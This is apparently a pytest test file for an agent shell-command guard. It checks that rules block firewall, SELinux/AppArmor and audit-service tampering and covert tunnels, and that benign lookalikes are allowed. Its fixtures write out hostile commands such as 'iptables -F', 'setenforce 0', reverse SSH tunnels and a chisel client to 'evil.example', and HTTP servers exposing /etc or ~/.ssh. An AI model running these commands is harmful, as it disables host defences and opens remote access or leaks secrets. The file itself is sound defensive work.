"""Tests for v0.35.0: firewall/MAC tampering (ASG-DEFENSE-001) & covert tunnels (ASG-TUNNEL-001)."""
from __future__ import annotations

import json
from pathlib import Path

import pytest

import agent_shell_guard as asg
from agent_shell_guard.cli import main
from agent_shell_guard.rules import BUILTIN_RULES

_SRC_ROOT = Path(__file__).resolve().parent.parent / "src" / "agent_shell_guard"


def test_v0350_version_70_rules_and_modularity(capsys: pytest.CaptureFixture[str]) -> None:
    assert asg.__version__ == "0.38.0"
    ids = [r.rule_id for r in BUILTIN_RULES]
    assert len(ids) == 77
    assert len(set(ids)) == 77
    assert {"ASG-DEFENSE-001", "ASG-TUNNEL-001"}.issubset(set(ids))

    assert main(["rules", "--json"]) == 0
    catalog = json.loads(capsys.readouterr().out)
    assert len(catalog) == 77
    cat_ids = {r["rule_id"] for r in catalog}
    assert {"ASG-DEFENSE-001", "ASG-TUNNEL-001"}.issubset(cat_ids)

    for fname, cap in (
        ("defense_tunnel_helpers.py", 280),
        ("rules_lolbin_wipe.py", 280),
        ("rules_catalog_core.py", 400),
    ):
        lines = len((_SRC_ROOT / fname).read_text(encoding="utf-8").splitlines())
        assert lines <= cap, f"{fname} has {lines} lines (ceiling {cap})"


@pytest.mark.parametrize(
    "cmd",
    [
        "ufw disable",
        "sudo ufw --force reset",
        "ufw default allow incoming",
        "iptables -F",
        "ip6tables --flush",
        "iptables -X CUSTOM",
        "iptables -P INPUT ACCEPT",
        "iptables --policy FORWARD ACCEPT",
        "nft flush ruleset",
        "nft delete table inet filter",
        "setenforce 0",
        "setenforce Permissive",
        "aa-teardown",
        "aa-disable /usr/sbin/sshd",
        "systemctl stop ufw",
        "systemctl disable --now auditd",
        "systemctl mask fail2ban.service",
        "service ufw stop",
        "service auditd stop",
    ],
)
def test_defense_tampering_blocked(cmd: str) -> None:
    res = asg.evaluate_command(cmd)
    assert res.blocked is True, f"Expected BLOCK for: {cmd}"
    assert any(f.rule_id == "ASG-DEFENSE-001" for f in res.findings), f"Missing ASG-DEFENSE-001 for: {cmd}"


@pytest.mark.parametrize(
    "cmd",
    [
        "ufw status",
        "ufw status verbose",
        "iptables -L -n -v",
        "iptables -S",
        "nft list ruleset",
        "setenforce 1",
        "aa-status",
        "systemctl status ufw",
        "systemctl restart nginx",
        "systemctl stop myapp.service",
        "service nginx status",
    ],
)
def test_benign_firewall_and_service_commands_allowed(cmd: str) -> None:
    res = asg.evaluate_command(cmd)
    assert not any(
        f.rule_id == "ASG-DEFENSE-001" for f in res.findings
    ), f"Unexpected ASG-DEFENSE-001 on: {cmd}"


@pytest.mark.parametrize(
    "cmd",
    [
        "ssh -N -R 0.0.0.0:8080:127.0.0.1:22 user@evil.example",
        "ssh -fNR 9000:localhost:5432 ops@jump.example",
        "ssh -o RemoteForward=8080:localhost:22 user@host.example",
        "ssh -R 80:localhost:3000 serveo.net",
        "ssh user@localhost.run",
        "ngrok http 8000",
        "ngrok tcp 22",
        "cloudflared tunnel --url http://127.0.0.1:8080",
        "cloudflared tunnel run my-tunnel",
        "chisel client evil.example:8000 R:socks",
        "bore local 8000 --to bore.pub",
        "frpc -c /tmp/frpc.toml",
        "lt --port 8080",
        "tmate -S /tmp/tmate.sock new-session -d",
        "python3 -m http.server 8000 --directory /etc",
        "python3 -m http.server 8000 --bind 0.0.0.0",
        "python3 -m http.server -d / 9000",
        "python3 -m http.server -d ~/.ssh 8888",
        "php -S 0.0.0.0:8080 -t /home/user",
        "php -S 127.0.0.1:8080 -t /etc",
        "ruby -run -e httpd /etc -p 8000",
        "busybox httpd -f -p 8080 -h /root",
        "busybox httpd -f -p 0.0.0.0:8080 -h ./dist",
    ],
)
def test_covert_tunnels_and_file_servers_blocked(cmd: str) -> None:
    res = asg.evaluate_command(cmd)
    assert res.blocked is True, f"Expected BLOCK for: {cmd}"
    assert any(f.rule_id == "ASG-TUNNEL-001" for f in res.findings), f"Missing ASG-TUNNEL-001 for: {cmd}"


@pytest.mark.parametrize(
    "cmd",
    [
        "ssh user@host.example",
        "ssh -i ~/.ssh/id_ed25519 user@host.example",
        "ssh -L 127.0.0.1:5432:localhost:5432 bastion.example",
        "python3 -m http.server 8000 --bind 127.0.0.1",
        "python3 -m http.server -b localhost -d ./dist 8080",
        "php -S 127.0.0.1:8080 -t ./public",
        "php -S localhost:8000",
        "busybox ls -la",
    ],
)
def test_benign_ssh_and_loopback_dev_servers_allowed(cmd: str) -> None:
    res = asg.evaluate_command(cmd)
    assert not any(
        f.rule_id == "ASG-TUNNEL-001" for f in res.findings
    ), f"Unexpected ASG-TUNNEL-001 on: {cmd}"
